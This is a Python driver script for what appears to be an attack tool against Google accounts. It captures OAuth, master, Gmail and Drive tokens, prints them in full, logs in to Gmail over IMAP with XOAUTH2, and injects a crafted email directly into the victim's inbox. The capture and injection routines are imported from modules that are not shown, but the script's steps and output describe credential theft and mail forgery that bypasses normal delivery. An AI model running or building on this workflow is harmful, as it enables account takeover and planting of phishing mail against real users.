from .inject import imap_inject, imap_test_connect, pick_email_details
from .oauth import login_and_get_credentials


def main() -> None:
    print("\n[*] Step 1: capture oauth_token...")
    creds = login_and_get_credentials()
    print("[*] oauth_token:", creds.oauth_token)
    print("[*] Master token:", creds.master_token)
    print("[*] Gmail token:", creds.gmail_access_token)
    print("[*] Drive token:", creds.drive_access_token)

    print("\n[*] Step 2: connect via IMAP (XOAUTH2)...")
    connection = imap_test_connect(
        creds.email,
        access_token=creds.gmail_access_token,
        master_token=creds.master_token,
    )
    if not connection["ok"]:
        print("[!] IMAP connection failed:", connection["error"])
        return
    print("[*] IMAP connected:", creds.email)

    print("\n[*] Step 3: inject email into INBOX...")
    details = pick_email_details()
    result = imap_inject(
        creds.email,
        access_token=creds.gmail_access_token,
        master_token=creds.master_token,
        details=details,
    )
    if not result["ok"]:
        print("[!] Injection failed:", result["error"])
        return
    print("[*] Email injected into", result["gmailUser"], "inbox.")
    if result.get("verified") is False:
        print("[!] APPEND returned OK, but Message-ID was not found in INBOX via IMAP SEARCH.")

    print("\n[*] Summary")
    print(f"    Email        : {creds.email}")
    print(f"    Master token : {creds.master_token}")
    print(f"    Gmail token  : {creds.gmail_access_token}")
    print(f"    Drive token  : {creds.drive_access_token}")
    print("\n[*] Done.")


if __name__ == "__main__":
    main()
